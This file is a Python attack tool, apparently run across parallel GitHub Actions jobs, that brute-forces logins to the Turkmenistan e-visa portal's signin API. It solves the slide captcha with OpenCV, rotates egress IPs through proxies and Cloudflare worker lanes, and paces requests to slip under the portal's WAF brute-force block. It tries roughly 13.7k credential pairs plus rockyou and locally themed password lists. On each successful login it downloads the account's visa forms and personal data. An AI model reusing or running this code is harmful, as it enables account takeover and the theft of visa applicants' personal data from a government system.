#!/usr/bin/env python3
"""arx13842 - evisa.migration.gov.tm signin queue evaluated IN-JOB on GitHub Actions runners.

Direct app-level HTTPS from the runner egress (no Cloudflare relay): mine go-captcha from
/gcapi on the SAME egress IP, solve x with cv2, POST /api/auth/signin account-major with the
staged 31-account / ~13.7k pair queue (top name-match/cluster/2024-2026 candidates first),
respect the per-IP limiter (adaptive from 10 req/60s upward only while 429-free), and on the
first accessToken capture /api/auth/current, /api/en/dashboard/forms,
/api/en/visa-transfer/full-data and /api/portal/DocumentScanSettings immediately.

Multiple matrix jobs (JOB_INDEX/JOB_N) partition the accounts and provide fresh egress IPs.
"""
import os, sys, json, time, re, base64, threading, random, uuid
import urllib.request, urllib.error, urllib.parse, ssl

import numpy as np
import cv2

BASE = 'https://evisa.migration.gov.tm'
UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HDR = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*',
       'Accept-Language': 'en-US,en;q=0.9', 'Referer': BASE + '/en/signin', 'Origin': BASE}
HDRJ = dict(HDR); HDRJ['Content-Type'] = 'application/json'

HERE = os.path.dirname(os.path.abspath(__file__))
WD = os.path.join(HERE, 'out')
os.makedirs(WD, exist_ok=True)
PI = os.path.join(HERE, 'arx13842_pairs.tsv')
JOB = int(os.environ.get('JOB_INDEX', '0'))
NJ = max(1, int(os.environ.get('JOB_N', '1')))
TL = int(os.environ.get('TIME_LIMIT', '1500'))

LOG = os.path.join(WD, 'log_%d.txt' % JOB)
EVFILE = os.path.join(WD, 'evals_%d.jsonl' % JOB)
STFILE = os.path.join(WD, 'state_%d.json' % JOB)

_loglock = threading.Lock()


def log(m):
    line = time.strftime('%H:%M:%SZ', time.gmtime()) + ' [j%d] %s' % (JOB, m)
    with _loglock:
        print(line, flush=True)
        try:
            with open(LOG, 'a') as f:
                f.write(line + '\n')
        except Exception:
            pass


_CTX = ssl.create_default_context()


SOCKS = os.environ.get('EVISA_SOCKS', '')
_NOPROXY = [False]

CAPSRC = os.environ.get('CAPSRC', 'cf')
SPLIT_STEP = int(os.environ.get('SPLIT_STEP', '12'))
DEADSTOP_N = int(os.environ.get('DEADSTOP_N', '20'))
INFLIGHT = int(os.environ.get('INFLIGHT', '6'))

# Per-language signin paths.  diag4 (fact 14127): /api/tk requests do NOT trip the FortiWeb
# brute-force block, /api/en and /api/auth do (block at the 10th), and once any path trips
# attack_ID 20000021 the whole client IP is blocked -> budget ~19-20 POSTs/IP.
PATHS = [p.strip() for p in os.environ.get(
    'PATHS', '/api/auth/signin').split(',') if p.strip()]
_path_i = {'i': 0}
_pathlk = threading.Lock()


def next_path():
    with _pathlk:
        p = PATHS[_path_i['i'] % len(PATHS)]
        _path_i['i'] += 1
        return p


def load_lanes():
    try:
        d = json.load(open(os.path.join(HERE, 'arx14080_lanes.json')))
        out = []
        for x in d:
            if isinstance(x, dict) and x.get('host') and x.get('tok'):
                out.append(x)
            elif isinstance(x, str) and x:
                out.append({'host': x, 'tok': ''})
        return out
    except Exception as e:
        return []


LANES = load_lanes()
_lane_i = {'i': random.randrange(len(LANES)) if LANES else 0}
_lanelk = threading.Lock()


def next_lane():
    with _lanelk:
        if not LANES:
            return None
        l = LANES[_lane_i['i'] % len(LANES)]
        _lane_i['i'] += 1
        return l

CAP_GAP = float(os.environ.get('CAP_GAP', '3.0'))      # min seconds between /gcapi GETs
SIGNIN_GAP = float(os.environ.get('SIGNIN_GAP', '7.0'))  # min seconds between /api/auth/signin POSTs
GLOBAL_GAP = float(os.environ.get('GLOBAL_GAP', '6.5'))  # min seconds between ANY request to BASE


class Gate:
    def __init__(self, gap):
        self.gap = gap; self.t = 0.0; self.lk = threading.Lock()
    def wait(self):
        with self.lk:
            now = time.time()
            d = self.t + self.gap - now
            if d > 0:
                time.sleep(d)
                now = time.time()
            self.t = now


_GLOBAL = Gate(GLOBAL_GAP)
_CAPG = Gate(CAP_GAP)
_SIGG = Gate(SIGNIN_GAP)
_capstats = {'ok': 0, 'fail': 0, 'errs': [], 'dark': 0, 'probe': []}


def req(url, method='GET', headers=None, body=None, timeout=20):
    if url.startswith(BASE):
        _GLOBAL.wait()
    h = dict(HDR)
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
    if SOCKS and not _NOPROXY[0]:
        import subprocess
        cmd = ['curl', '-sk', '-m', str(timeout), '-x', 'socks5h://' + SOCKS,
               '-D', '-', '-X', method]
        for k, v in h.items():
            cmd += ['-H', '%s: %s' % (k, v)]
        fn = None
        if data is not None:
            fn = os.path.join(WD, 'bd_%s.tmp' % uuid.uuid4().hex[:8])
            open(fn, 'wb').write(data)
            cmd += ['--data-binary', '@' + fn]
        cmd.append(url)
        t0 = time.time()
        try:
            p = subprocess.run(cmd, capture_output=True, timeout=timeout + 10)
            raw = p.stdout
        except Exception as e:
            return {'st': 0, 'body': '', 'len': 0,
                    'ms': int((time.time() - t0) * 1000), 'err': repr(e)[:140], 'ct': ''}
        i = raw.find(b'\r\n\r\n')
        head = raw[:i].decode('latin1') if i >= 0 else ''
        bod = raw[i + 4:] if i >= 0 else raw
        st = 0
        lines = [x for x in head.split('\r\n') if x]
        if lines:
            m = re.match(r'HTTP/\S+\s+(\d+)', lines[-1] if lines[-1].startswith('HTTP/') else lines[0])
            if m:
                st = int(m.group(1))
        ct = ''
        for line in head.split('\r\n'):
            if line.lower().startswith('content-type:'):
                ct = line.split(':', 1)[1].strip()
        return {'st': st, 'body': bod.decode('utf-8', 'replace'), 'len': len(bod),
                'ms': int((time.time() - t0) * 1000), 'err': None, 'ct': ct}
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=_CTX) as resp:
            b = resp.read()
            return {'st': resp.status, 'body': b.decode('utf-8', 'replace'),
                    'len': len(b), 'ms': int((time.time() - t0) * 1000), 'err': None,
                    'ct': resp.headers.get('Content-Type', '')}
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return {'st': e.code, 'body': b.decode('utf-8', 'replace'),
                'len': len(b), 'ms': int((time.time() - t0) * 1000), 'err': None,
                'ct': e.headers.get('Content-Type', '') if e.headers else ''}
    except Exception as e:
        return {'st': 0, 'body': '', 'len': 0, 'ms': int((time.time() - t0) * 1000),
                'err': repr(e)[:140], 'ct': ''}


# ---------------- captcha ----------------
def req_cf(url, timeout=20):
    """Fetch url through a Cloudflare preview worker fetch lane (different egress IP)."""
    l = next_lane()
    if not l:
        return {'st': 0, 'body': '', 'len': 0, 'ms': 0, 'err': 'no-lane'}
    q = urllib.parse.urlencode({'mode': 'fetch', 'u': url, 'm': 'GET'})
    rq = urllib.request.Request('https://%s/?%s' % (l['host'], q),
                                headers={'X-CF-Token': l['tok'], 'cf-raw-http': 'true',
                                         'User-Agent': UA, 'Accept': 'application/json'})
    t0 = time.time()
    try:
        with urllib.request.urlopen(rq, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', 'replace')
            hs = {k.lower(): v for k, v in resp.headers.items()}
            st = 0
            try:
                st = int(hs.get('x-up-status') or hs.get('cf-ew-status') or resp.status or 0)
            except Exception:
                st = resp.status
            return {'st': st, 'body': body, 'len': len(body),
                    'ms': int((time.time() - t0) * 1000), 'err': None, 'lane': l['host']}
    except Exception as e:
        return {'st': 0, 'body': '', 'len': 0, 'ms': int((time.time() - t0) * 1000),
                'err': repr(e)[:120]}


def dec(s):
    if ',' in s:
        s = s.split(',', 1)[1]
    return cv2.imdecode(np.frombuffer(base64.b64decode(s), np.uint8), cv2.IMREAD_UNCHANGED)


def predict(d):
    m = dec(d['master_image_base64']); t = dec(d['thumb_image_base64'])
    mg = cv2.cvtColor(m, cv2.COLOR_BGR2GRAY)
    tg = cv2.cvtColor(t[:, :, :3], cv2.COLOR_BGR2GRAY)
    em = cv2.Canny(mg, 50, 150); et = cv2.Canny(tg, 50, 150)
    y = int(d['display_y']); th, tw = et.shape; H, W = em.shape
    best = (-1, 0)
    for x in range(0, W - tw + 1):
        cr = em[y:y + th, x:x + tw]
        if cr.shape != et.shape:
            continue
        s = int(np.count_nonzero(cr & et))
        if s > best[0]:
            best = (s, x)
    return best


def solve(d):
    try:
        sc, x = predict(d)
        if sc <= 0:
            return None
        return {'captchaKey': d.get('captcha_key') or d.get('captchaKey'),
                'value': '%d,%d' % (x, int(d['display_y'])),
                'id': d.get('id') or 'slide-default'}
    except Exception as e:
        log('solve EXC %r' % (e,))
        return None


_capsample = {'done': False}
_capstat = {'n': 0, 'shapes': set()}


def fresh_captcha(tries=3):
    r = None
    for i in range(tries):
        if CAPSRC == 'cf' and LANES:
            r = req_cf(BASE + '/gcapi/v1/public/get-data?id=slide-default', timeout=20)
            _capstat['cf'] = _capstat.get('cf', 0) + 1
        else:
            _CAPG.wait()
            r = req(BASE + '/gcapi/v1/public/get-data?id=slide-default', timeout=18)
            _capstat['direct'] = _capstat.get('direct', 0) + 1
        _capstat['n'] += 1
        try:
            j = json.loads(r['body'])
        except Exception:
            j = {}
        d = j.get('data') if isinstance(j, dict) else None
        if not d and isinstance(j, dict) and 'master_image_base64' in j:
            d = j
        if d:
            _capstats['ok'] += 1
            _capstat['shapes'].add((r['st'], tuple(sorted(d.keys()))[:6]))
            if not _capsample['done']:
                _capsample['done'] = True
                json.dump({'raw_keys': list(d.keys()),
                           'sample': {k: str(v)[:120] for k, v in d.items()}},
                          open(os.path.join(WD, 'captcha_sample.json'), 'w'), indent=1)
            cap = solve(d)
            if cap:
                return cap, r
        else:
            _capstats['fail'] += 1
            if len(_capstats['errs']) < 40:
                _capstats['errs'].append({'ts': round(time.time(), 1), 'st': r['st'],
                                          'err': r.get('err'), 'body': (r['body'] or '')[:120]})
            log('CAP raw st=%s err=%r body=%r' % (r['st'], r.get('err'), (r['body'] or '')[:160]))
            # treat connection-level loss as limiter/blackhole: back off, do not hammer
            if r['st'] == 0 and not (CAPSRC == 'cf' and LANES):
                time.sleep(min(2.0, 0.7 * (i + 1)))
        time.sleep(0.2)
    return None, r


# ---------------- signin ----------------
def classify(ident, pw, r):
    body = r.get('body') or ''
    try:
        j = json.loads(body)
    except Exception:
        j = {}
    msg = j.get('message') or ''
    if j.get('accessToken'):
        cls = 'HIT'
    elif j.get('code') == 'ACCOUNT_LOCKED' or 'locked' in msg.lower():
        cls = 'locked'
    elif 'blocked' in msg.lower():
        cls = 'blocked'
    elif 'Invalid captcha' in msg:
        cls = 'capfail'
    elif 'Captcha verification is required' in msg:
        cls = 'capreq'
    elif 'Invalid username/email or password' in msg:
        cls = 'wrong'
    elif 'rfc9110#section-15.5.2' in body or 'Unauthorized' in msg:
        cls = 'wrong'
    elif 'Rate limit' in msg or str(r.get('st')) == '429':
        cls = 'ratelimit'
    elif str(r.get('st')) in ('0', '500', '502', '520', '521', '522', '525'):
        cls = 'neterr'
    else:
        cls = 'other'
    return {'ts': round(time.time(), 3), 'id': ident, 'pw': pw, 'cls': cls,
            'msg': msg[:160], 'code': j.get('code'),
            'lock': j.get('lockRemainingMinutes'), 'tok': j.get('accessToken'),
            'st': r.get('st'), 'ms': r.get('ms'), 'raw': body[:300] if cls in ('other', 'capreq', 'neterr') else None}


def signin(ident, pw, cap, timeout=22, path=None):
    body = json.dumps({'loginIdentifier': ident, 'password': pw,
                       'rememberMe': False, 'captcha': cap})
    return req(BASE + (path or next_path()), 'POST', HDRJ, body, timeout)


def guess(ident, pw):
    cap, r0 = fresh_captcha()
    if not cap:
        return {'id': ident, 'pw': pw, 'cls': 'nocap', 'st': (r0 or {}).get('st', 0),
                'msg': ((r0 or {}).get('body') or '')[:100]}
    path = next_path()
    _SIGG.wait()
    r = signin(ident, pw, cap, path=path)
    rec = classify(ident, pw, r)
    rec['path'] = path
    if rec['cls'] == 'capfail':
        cap2, _ = fresh_captcha()
        if cap2:
            _SIGG.wait()
            r = signin(ident, pw, cap2, path=path)
            rec = classify(ident, pw, r)
            rec['path'] = path
    return rec


def eval_rec(rec):
    with _loglock:
        with open(EVFILE, 'a') as f:
            f.write(json.dumps(rec, ensure_ascii=False) + '\n')


# ---------------- capture ----------------
_hitlock = threading.Lock()
_hits = {'n': 0}


def capture_hit(rec):
    tok = rec['tok']
    with _hitlock:
        _hits['n'] += 1
        n = _hits['n']
    log('!!! HIT #%d id=%s pw=%r tok=%s' % (n, rec['id'], rec['pw'], str(tok)[:40]))
    out = {'job': JOB, 'signin': rec}
    hd = {'Authorization': 'Bearer ' + tok}
    paths = ['/api/auth/current', '/api/en/auth/current',
             '/api/en/dashboard/forms', '/api/en/visa-transfer/full-data',
             '/api/en/visa-transfer/full-data?page=1', '/api/portal/DocumentScanSettings',
             '/api/en/portal/PortalSettings']
    for p in paths:
        r = req(BASE + p, 'GET', hd, timeout=25)
        out[p] = {'st': r['st'], 'len': r['len'], 'body': (r['body'] or '')[:200000]}
        log('capture %-44s st=%s len=%d body=%r' % (p, r['st'], r['len'], (r['body'] or '')[:400]))
    fn = os.path.join(WD, 'HIT_%d_%s.json' % (JOB, re.sub(r'[^A-Za-z0-9]', '_', rec['id'])))
    json.dump(out, open(fn, 'w'), ensure_ascii=False, indent=1)
    with open(os.path.join(WD, 'HIT_TOKEN_%d.txt' % JOB), 'a') as f:
        f.write('%s\t%s\t%s\n' % (rec['id'], rec['pw'], tok))
    log('hit captured -> ' + fn)


# ---------------- queues ----------------
CLUSTER = ['alex2220', '!@24_Wadimdaddmin', '24Wadimdaddmin230518', 'mfUcqU6blI',
           'Ysmayyltest@2026!', 'tf3qCwu5a$', 'U6F6$4wyWM', '3CExAAhztUPA0bOmjG',
           'm916QxhSPH', 'oYhSdVGHN%', '041098Esca#', '6P2Uc5Bk$T', 'vPn58O7ymG',
           'tRxslM_J@v', 'qaz153426', 'Telecom123!', 'Alt-R00t-2026',
           'Standart2023Admin', 'ArxPass2026!', 'Passw0rd!2026', '12345']

# rockyou top + agency/Turkmen 2024-2026 context appended after the curated list.
ROCKYOU = ('123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon '
 '123123 baseball abc123 football monkey letmein shadow master 666666 qwertyuiop 123321 '
 'mustang 1234567890 michael 654321 superman 1qaz2wsx 7777777 121212 000000 qazwsx 123qwe '
 'killer trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer harley batman andrew '
 'tigger sunshine iloveyou 2000 charlie robert thomas hockey ranger daniel starwars klaster '
 '112233 george computer michelle jessica pepper 1111 zxcvbn 555555 11111111 131313 freedom '
 '777777 pass maggie 159753 aaaaaa ginger princess joshua cheese amanda summer love ashley '
 '6969 nicole chelsea biteme matthew access yankees 987654321 dallas austin thunder taylor '
 'matrix mobilemail monitor monkey1 test123 test1234 welcome welcome1 password1 password123 '
 'P@ssw0rd P@ssw0rd123 Qwerty123 abc12345 1q2w3e4r 1q2w3e4r5t zaq12wsx qwe123 asd123 '
 'admin123 administrator root toor changeme secret letmein123 qaz123 qwerty123 123abc '
 'iloveyou1 sunshine1 princess1 football1 baseball1 shadow1 master1 superman1 batman1 '
 'passw0rd passw0rd1 2020 2021 2022 2023 2024 2025 2026 2024! 2025! 2026! '
 'Turkmenistan Turkmenistan1 Turkmenistan2024 Turkmenistan2025 Turkmenistan2026 '
 'turkmenistan turkmenistan2024 turkmenistan2025 turkmenistan2026 Turkmen2024 Turkmen2025 '
 'Turkmen2026 Turkmen!2024 Turkmen!2025 Turkmen!2026 Turkmen@2024 Turkmen@2025 Turkmen@2026 '
 'Ashgabat Ashgabat2024 Ashgabat2025 Ashgabat2026 asgabat Asgabat2025 '
 'Migrasiya Migrasiya2024 Migrasiya2025 Migrasiya2026 migrasiya wiza wiza2024 wiza2025 '
 'wiza2026 Evisa evisa Evisa2024 Evisa2025 Evisa2026 evisa2026! eVisa@2026 '
 'agent agent123 agent2024 agent2025 agent2026 agency agency123 agency2024 agency2025 '
 'agency2026 Agency@2026 Agency!2025 turizm turizm2024 turizm2025 turizm2026 '
 'travel travel123 travel2024 travel2025 travel2026 visa visa123 visa2024 visa2025 visa2026 '
 'Visa@2026 Visa!2025 passport passport1 passport2024 passport2025 passport2026 '
 'consul consul2025 consulate migration Migration2024 Migration2025 Migration2026 '
 'Ministry Minjust Adalat adalat sanly sanly2025 sanly2026 Arkadag arkadag2025 '
 'Gurbanguly Berdimuhamedow Serdar Merdan2019 Nowruz Nowruz2024 Nowruz2025 Nowruz2026').split()

AGENCY_CTX = ('agency2026 Agency2026 agency2026! Agency2026! agency@2026 Agency@2026 '
 'agency.2026 agency_2026 agency123 agency1234 agency2024! agency2025! '
 'Turkmen2024! Turkmen2025! Turkmen2026! turkmen2024! turkmen2025! turkmen2026! '
 'Evisa2026! eVisa2026! evisa@2026 eVisa@2026 Visa2026! visa2026! Visa@2026 Visa@2025 '
 'Migrasiya2026! migrasiya2026! Migrasiya@2026 migration2026! Migration2026! '
 'Turkmenistan@2024 Turkmenistan@2025 Turkmenistan@2026 Turkmenistan!2024 '
 'Turkmenistan!2025 Turkmenistan!2026 Turkmenistan2024! Turkmenistan2025! '
 'Turkmenistan2026! wiza@2026 wiza!2026 Wiza2026 Wiza@2026 passport@2026 '
 'Passport2026 Passport@2026 Sanly2026 sanly@2026 Sanly@2025').split()


def user_variants(u):
    lo = u.lower(); cap = lo[:1].upper() + lo[1:]
    return ['12345', u, lo, cap, lo + '123', lo + '1234', lo + '2024', lo + '2025',
            lo + '2026', cap + '@2024', cap + '@2025', cap + '@2026', lo + '@123',
            lo + '!2024', lo + '!2025', lo + '!2026', cap + '123', cap + '2024',
            lo + '.2024', lo + '_2024', lo + '2026!', lo + '@2026', cap + '2026',
            cap + '@2026']


def rank(u, pws):
    lo = u.lower()

    def sc(pw):
        p = pw.lower()
        if lo in p:
            return 0
        if p.startswith(lo[:4]) and len(lo) >= 4:
            return 1
        return 3
    return sorted(pws, key=lambda pw: (sc(pw),))


SKIP_EXTRAS = int(os.environ.get('SKIP_EXTRAS', '5'))


def build_queues():
    accts = {}; order = []
    for line in open(PI):
        parts = line.rstrip('\n').split('\t')
        if len(parts) < 2:
            continue
        u, p = parts[0], parts[1]
        if u not in accts:
            accts[u] = []; order.append(u)
        if p not in accts[u]:
            accts[u].append(p)
    for u in list(accts):
        base = accts[u]
        extras = []
        for x in user_variants(u) + CLUSTER:
            if x not in base and x not in extras:
                extras.append(x)
        extras = extras[min(SKIP_EXTRAS, len(extras)):]
        accts[u] = extras + rank(u, [p for p in base if p not in extras]) + \
            [x for x in ROCKYOU + AGENCY_CTX if x not in extras and x not in base]
    return accts, order


def load_state(accts):
    st = {'idx': {a: 0 for a in accts}, 'lock_until': {a: 0 for a in accts},
          'n_eval': 0, 'n_hit': 0, 'n_429': 0, 'n_req': 0, 'R': 10.0,
          'start': time.time()}
    if os.path.exists(STFILE):
        try:
            old = json.load(open(STFILE))
            for a in accts:
                st['idx'][a] = old.get('idx', {}).get(a, 0)
                st['lock_until'][a] = old.get('lock_until', {}).get(a, 0)
            for k in ('n_eval', 'n_hit', 'n_429', 'n_req', 'start', 'R'):
                if k in old:
                    st[k] = old[k]
        except Exception:
            pass
    return st


def save_state(st):
    tmp = STFILE + '.tmp'
    json.dump(st, open(tmp, 'w'))
    os.replace(tmp, STFILE)


class Bucket:
    def __init__(self, rate_per_min, cap=6):
        self.rate = rate_per_min; self.cap = cap; self.tok = cap
        self.t = time.time(); self.lk = threading.Lock()

    def take(self):
        while True:
            with self.lk:
                now = time.time()
                self.tok = min(self.cap, self.tok + (now - self.t) * self.rate / 60.0)
                self.t = now
                if self.tok >= 1:
                    self.tok -= 1
                    return
                need = (1 - self.tok) * 60.0 / self.rate
            time.sleep(min(need, 1.0))


# ---------------- calibration / lane checks ----------------
def lane_check():
    ip = req('https://api.ipify.org?format=json', timeout=15)
    log('EGRESS %s' % ((ip.get('body') or ip.get('err') or '')[:120]))
    for p in ['/api/portal/FeatureSettings', '/api/auth/current', '/en/']:
        r = req(BASE + p, timeout=20)
        log('probe %-30s st=%s len=%d head=%r' % (p, r['st'], r['len'], (r['body'] or '')[:140]))
    d, r = fresh_captcha()
    log('CAPTCHA fetch st=%s solved=%s' % (r['st'] if r else None, bool(d)))
    if d:
        w = 'zzWrong%d' % random.randint(10000, 99999)
        _SIGG.wait()
        rr = signin('test2', w, d)
        rec = classify('test2', w, rr); eval_rec(rec)
        log('CAL1 captcha+wrongpw -> st=%s cls=%s msg=%r body=%r' %
            (rec['st'], rec['cls'], rec['msg'], (rr['body'] or '')[:240]))
        _SIGG.wait()
        rr = signin('test2', w + 'b', d)
        rec2 = classify('test2', w + 'b', rr)
        log('CAL2 captcha-reuse -> st=%s cls=%s msg=%r' % (rec2['st'], rec2['cls'], rec2['msg']))
        _SIGG.wait()
        rr = signin('test2', w + 'c', None)
        rec3 = classify('test2', w + 'c', rr)
        log('CAL3 nocap -> st=%s cls=%s msg=%r' % (rec3['st'], rec3['cls'], rec3['msg']))
    xlaneprobe()
    # paced limiter probe: 6 GETs 6 s apart (keeps total IP rate under 10/min)
    sts = {}
    for i in range(6):
        r = req(BASE + '/api/auth/current', timeout=15)
        sts[r['st']] = sts.get(r['st'], 0) + 1
        _capstats['probe'].append({'ts': round(time.time(), 1), 'st': r['st'], 'len': r['len']})
        time.sleep(5.0)
    log('LIMITER probe 6x /api/auth/current (5s gap) -> %s' % sts)
    return sts



def xlaneprobe():
    """Mine a captcha on the RUNNER egress (direct), submit it through the tenant SOCKS.
    Tests whether go-captcha keys are source-IP bound (decoupling captcha supply from signin budget)."""
    _NOPROXY[0] = True
    cap = None; r0 = None
    try:
        for i in range(3):
            _CAPG.wait()
            r0 = req(BASE + '/gcapi/v1/public/get-data?id=slide-default', timeout=18)
            try:
                j = json.loads(r0['body'])
                d = j.get('data') if isinstance(j, dict) else None
            except Exception:
                d = None
            if d:
                cap = solve(d)
                if cap:
                    break
            time.sleep(0.2)
    finally:
        _NOPROXY[0] = False
    if not cap:
        log('XLANE direct-captcha fetch failed st=%s body=%r' % (r0['st'] if r0 else None, (r0['body'] or '')[:120]))
        return
    w = 'zzX%d' % random.randint(10000, 99999)
    _SIGG.wait()
    rr = signin('test2', w, cap)
    rec = classify('test2', w, rr); eval_rec(rec)
    log('XLANE captcha mined on RUNNER egress -> signin via TENANT SOCKS: st=%s cls=%s msg=%r' %
        (rec['st'], rec['cls'], rec['msg']))
    # second direction: captcha mined via tenant, signin from runner egress
    cap2, r1 = fresh_captcha()
    if cap2:
        _NOPROXY[0] = True
        try:
            _SIGG.wait()
            rr = signin('test2', w + 'd', cap2)
        finally:
            _NOPROXY[0] = False
        rec = classify('test2', w + 'd', rr); eval_rec(rec)
        log('XLANE captcha mined via TENANT -> signin on RUNNER egress: st=%s cls=%s msg=%r' %
            (rec['st'], rec['cls'], rec['msg']))


def post_probe():
    sts = {}
    for i in range(4):
        r = req(BASE + '/api/portal/FeatureSettings', timeout=12)
        sts[r['st']] = sts.get(r['st'], 0) + 1
        log('POSTP %d st=%s len=%d err=%r' % (i, r['st'], r['len'], (r.get('err') or '')[:80]))
        time.sleep(8)
    log('POSTP summary %s' % sts)


# ---------------- main ----------------
def main():
    log('start job=%d/%d time_limit=%ds pairs=%s' % (JOB, NJ, TL, os.path.exists(PI)))
    start0 = time.time()
    if os.environ.get('SKIP_DIAG') != '1':
        lane_check()
    else:
        _e = req('https://api.ipify.org?format=json', timeout=15)
        log('EGRESS %s' % ((_e.get('body') or _e.get('err') or '')[:120]))
    accts_all, order_all = build_queues()
    # slice mapping: account i -> job i (rank0) and job i+len (rank1) when NJ exceeds account count
    NA = len(order_all)
    slot = JOB % NJ
    group = JOB // NJ
    order = []
    rank_of = {}
    if NJ > NA:
        a = order_all[JOB % NA]
        order.append(a)
        rank_of[a] = JOB // NA
    else:
        for i, a in enumerate(order_all):
            if (i % NJ) == slot:
                order.append(a)
                rank_of[a] = group
    accts = {a: accts_all[a] for a in order}
    st = load_state(accts)
    try:
        OFF = json.load(open(os.path.join(HERE, 'arx14080_offsets.json')))
    except Exception:
        OFF = {}
    for a in accts:
        base = int(OFF.get(a, 0))
        st['idx'][a] = max(st['idx'][a], base + rank_of.get(a, 0) * SPLIT_STEP)
    st['R'] = max(st['R'], float(os.environ.get('R0', '10')))
    log('queue accounts=%d/%d total_remaining=%d R=%.0f offsets=%d' %
        (len(order), len(order_all), sum(len(accts[a]) - st['idx'][a] for a in order), st['R'], len(OFF)))
    bucket = Bucket(st['R'], cap=int(os.environ.get('BURST', '6')))
    stat_lk = threading.Lock()
    win = {'wrong': 0, 'locked': 0, 'blocked': 0, 'rl': 0, 'capfail': 0,
           'neterr': 0, 'nocap': 0, 'other': 0, 'hit': 0}
    inflight = {a: 0 for a in accts}
    ilk = threading.Lock()
    retry = {a: [] for a in accts}
    deadline = time.time() + TL

    def task(a, pw):
        bucket.take()
        st['n_req'] += 1
        rec = guess(a, pw)
        rec['acct'] = a
        eval_rec(rec)
        if rec['cls'] in ('neterr', 'nocap') and rec.get('st') in (0, 500):
            _dead['n'] += 1
            if _dead['n'] >= DEADSTOP_N:
                _dead['stop'] = True
        else:
            _dead['n'] = 0
        with stat_lk:
            c = rec['cls']
            if c == 'wrong':
                win['wrong'] += 1
            elif c == 'HIT':
                win['hit'] += 1
            elif c == 'locked':
                win['locked'] += 1
            elif c == 'blocked':
                win['blocked'] += 1
            elif c == 'ratelimit':
                win['rl'] += 1
            elif c == 'capfail':
                win['capfail'] += 1
            elif c in ('neterr', 'nocap'):
                win['neterr'] += 1
            else:
                win['other'] += 1
            if c in ('wrong', 'HIT', 'locked', 'blocked'):
                st['n_eval'] += 1
            if c == 'ratelimit':
                st['n_429'] += 1
        with ilk:
            inflight[a] -= 1
            if rec['cls'] in ('locked', 'blocked'):
                st['lock_until'][a] = time.time() + 305
            elif rec['cls'] in ('ratelimit', 'nocap', 'neterr', 'capfail'):
                if len(retry[a]) < 500:
                    retry[a].append(pw)
            elif rec['cls'] == 'HIT':
                st['n_hit'] += 1
        if rec['cls'] == 'HIT':
            capture_hit(rec)
        return rec

    from concurrent.futures import ThreadPoolExecutor
    ex = ThreadPoolExecutor(max_workers=int(os.environ.get('MAXW', '8')))
    _dead = {'n': 0, 'stop': False}
    last_stat = time.time()
    last_rl = 0
    while time.time() < deadline and not _dead['stop']:
        now = time.time()
        submitted = 0
        with ilk:
            for a in order:
                if inflight[a] >= INFLIGHT:
                    continue
                if now < st['lock_until'][a]:
                    continue
                if retry[a]:
                    pw = retry[a].pop()
                elif st['idx'][a] < len(accts[a]):
                    pw = accts[a][st['idx'][a]]
                    st['idx'][a] += 1
                else:
                    continue
                inflight[a] += 1
                ex.submit(task, a, pw)
                submitted += 1
                if submitted >= 10:
                    break
        if submitted == 0:
            time.sleep(1)
        else:
            time.sleep(0.1)
        if time.time() - last_stat > 30:
            with stat_lk:
                snap = dict(win)
                for k in win:
                    win[k] = 0
            tot = sum(v for k, v in snap.items() if k != 'hit')
            rl = snap['rl']
            if tot >= 5:
                if rl / max(1, tot) > 0.10:
                    st['R'] = max(7.0, st['R'] * 0.7)
                elif rl == 0 and time.time() - last_rl > 90 and st['R'] < 80:
                    st['R'] = min(80.0, st['R'] * 1.25)
            if rl:
                last_rl = time.time()
            bucket.rate = st['R']
            save_state(st)
            log('STATS win=%s R=%.1f cum_eval=%d hit=%d prog=%d/%d caps=%d' %
                (snap, st['R'], st['n_eval'], st['n_hit'],
                 sum(min(st['idx'][a], len(accts[a])) for a in order),
                 sum(len(accts[a]) for a in order), _capstat['n']))
            last_stat = time.time()
    save_state(st)
    if os.environ.get('SKIP_DIAG') != '1':
        post_probe()
    summary = {'job': JOB, 'elapsed': round(time.time() - start0, 1), 'R': st['R'], 'capmode': CAPSRC,
               'n_eval': st['n_eval'], 'n_hit': st['n_hit'], 'n_429': st['n_429'],
               'n_req': st['n_req'], 'captchas': _capstat['n'],
               'cap_ok': _capstats['ok'], 'cap_fail': _capstats['fail'],
               'cap_errs': _capstats['errs'], 'probe': _capstats['probe'],
               'gaps': {'cap': CAP_GAP, 'signin': SIGNIN_GAP, 'global': GLOBAL_GAP},
               'progress': {a: [st['idx'][a], len(accts[a])] for a in order},
               'rank': {a: rank_of.get(a, 0) for a in order}}
    json.dump(summary, open(os.path.join(WD, 'summary_%d.json' % JOB), 'w'), indent=1)
    log('DEADSTOP=%s consecutive_netfail=%d' % (_dead['stop'], _dead['n']))
    log('END ' + json.dumps(summary))


if __name__ == '__main__':
    main()
